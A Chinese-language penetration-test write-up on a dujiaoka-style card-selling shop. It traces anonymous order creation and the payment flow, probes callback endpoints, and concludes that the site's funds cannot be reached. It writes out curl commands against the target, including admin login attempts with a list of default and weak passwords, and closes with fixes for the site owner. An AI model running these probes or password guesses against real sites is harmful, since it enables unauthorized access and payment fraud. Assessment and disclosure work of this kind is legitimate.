# 独角数卡(dujiaoka)变体发卡站 —— 资金链路还原与「为何资金面打不通」

> 结论先行：**匿名下单链可打通（真实订单落库），但该站支付面是「静态个人微信收款码 + 后台人工核对」，不存在任何可伪造签名的支付回调/代付 API，资金无法技术下达到账。** 本文是同类目标上"打到资金面"的快速定性与止损口径。

## 指纹与前置
- 独角数卡 dujiaoka 变体：Laravel，nginx/1.22.0，前台路由挂根路径（`/dujiaoka` 返回 Laravel 404），后台 Dcat Admin 2.0.24-beta（`/admin/auth/login`）。
- 首页 title 形如「XX发卡站 - 24小时自动发货的小店」。
- 前置：目标可达（境外常需代理，如 `-x 127.0.0.1:7891`）；**下单无需任何账号/cookie**，只需 `/buy/{gid}` 页面里的 `_token`。

## 步骤 1：匿名取商品下单表单（同时判定数量字段名）
```
curl -s -x <proxy> -A "$UA" -c ck.txt 'http://<TARGET>/buy/<gid>'
```
- 判据 200，表单 `action=https://<TARGET>/create-order`，字段：`_token / gid / email / by_amount / payway`。
- **坑：数量字段是 `by_amount`，不是 `num`**；传 `num` 回「请正确填写购买数量」。
- `payway=24` 表示微信个人码通道（不同站 payway id 可能不同，以表单实际值/后台为准）。

## 步骤 2：匿名下单（生成真实订单）
```
curl -s -x <proxy> -A "$UA" -b ck.txt -c ck.txt \
 -X POST 'http://<TARGET>/create-order' \
 -H 'Content-Type: application/x-www-form-urlencoded' \
 --data '_token=<TOK>&gid=<gid>&email=test@example.com&payway=24&by_amount=1'
```
- 判据：`HTTP 302 Location: https://<TARGET>/bill/<SN>`，`Set-Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
- 订单落库、商品自动发货标记生效（delivery_way=0）。

## 步骤 3：还原支付跳转链
```
/bill/<SN> → 「立即支付」
→ /pay-gateway/%252Fpay%252Fwxmonitor/wxmonitor/<SN> (302)
→ /pay/wxmonitor/wxmonitor/<SN> (200 收款页)
```

## 步骤 4：看收款页实质 → 这就是卡点
```
curl -s -x <proxy> -A "$UA" 'http://<TARGET>/pay/wxmonitor/wxmonitor/<SN>'
```
- 200 HTML「微信扫码支付 ¥<金额> 订单号：<SN>」，正文含静态图片 `<img src=".../uploads/wxqrcode.jpg">`（站点自带的**个人微信收款码**）。
- 前端仅 JS 轮询 `/user/api/index/query` 判断 `if (o.status === 4)` 为支付成功。
- **没有任何 sign/verify 逻辑，没有 notify/callback 端点。**

## 步骤 5：状态语义（收款页 JS + query 接口坐实）
- `-1` = 已过期/未支付；`1` = 待支付；`2/3` = 支付成功发货中；`4` = 已完成（= Order::COMPLETED，secret 接口唯一放行值）。
- 下单后匿名 `POST /user/api/index/query keywords=<SN>` → `{"code":200,"data":[{...,"status":-1,"amount":0.12}]}`。

## 步骤 6：通道盘点（证明无回调面）
逐条打，别重复重试命中任一条即可停：
```
curl -s -x <proxy> -o /dev/null -w '%{http_code} ' 'http://<TARGET>/pay/epusdt/notify_url' # 405（Epusdt 路由存在但本站未启用）
curl -s -x <proxy> -o /dev/null -w '%{http_code} ' 'http://<TARGET>/pay/wxmonitor/notify' # 404
curl -s -x <proxy> -o /dev/null -w '%{http_code} ' 'http://<TARGET>/pay/yipay/notify' # 404
curl -s -x <proxy> -o /dev/null -w '%{http_code} ' 'http://<TARGET>/api/v1/order/status' # 404
```
- **结论**：本站无签名验签回调面；支付成功判定 100% 靠后台管理员肉眼核对微信到账后手工改单。发卡站是"进货型"（买家→站主），**根本没有代付/提现下发口**，不存在让钱"下发"的链路。

## 后台面（本路径唯一可能的替代，但本轮未命中）
```
# 取 CSRF 后提交
curl -s -x <proxy> -c a.txt 'http://<TARGET>/admin/auth/login' # 取 _token
curl -s -x <proxy> -b a.txt -X POST 'http://<TARGET>/admin/auth/login' \
 --data '_token=<T>&username=admin&password=XXXXXXXX&remember=1' # {"status":false,"errors":{"username":"账号或密码错误"}}
```
- 7 组口令（admin/{admin,admin888,123456,admin123,dujiaoka,Dujiaoka@2024,admin@123}）、test/test、13 个用户名枚举、空/带空格、query parameter validation 引号/CVE 探测、不存在 `__x__` —— **全部回同一「账号或密码错误」，无用户枚举 oracle，无绕过**。
- 买家侧 `/user/authentication/login`、`/user/dashboard/index`、`/user/recharge/index`、`/user/personal/purchaseRecord` 全 404（模板残留），无注册/充值入口可绕。

## 判据汇总 / 常见失败原因
| 项 | 判据 | 常见失败原因 |
|-|-|-|
| 匿名下单 | 302 → /bill/<SN> 且 Set-Cookie dujiaoka_orders | 数量字段写成 num；_token 过期；gid 下架/无库存 |
| 收款页 | 200 且含 /uploads/wxqrcode.jpg + `status === 4` 轮询脚本 | 拿到的是 SPA 外壳/错误页，代理劫持 DNS |
| 回调面 | notify 类端点 404/405 | 见到 200 就以为可伪造——务必核对是否有 sign 验签 |
| 后台 | 登录 200 {"status":true} 且下发 remember_admin_* | 默认/弱口令不中即止，别硬爆 |

## 务实口径（止损）
- 命中"静态个人码 + 人工核对"这一形态，**直接判定资金面打不通，停止在该站上继续投入**。技术手段无法制造 status=4。
- 与 finding#67（query 匿名枚举 + secret 单号查单）配合关：那条通道成立，但触发条件（站内真实出现已完成订单）不由验证者控制；本条含实际下单证据但**无到账证据，资金下发未成功**。

## 修复建议（给目标方）
1. 收款改用具名验签回调的网关（微信商户 Native / 易支付均带 sign），弃用静态个人码 + 人工改单。
2. `/user/api/index/query` 加买家归属校验 + 限频 + 限 LIKE 通配；secret 校验 order.email 与会话。
3. 后台强口令 + 登录限速。
4. 生产关闭 APP_DEBUG。
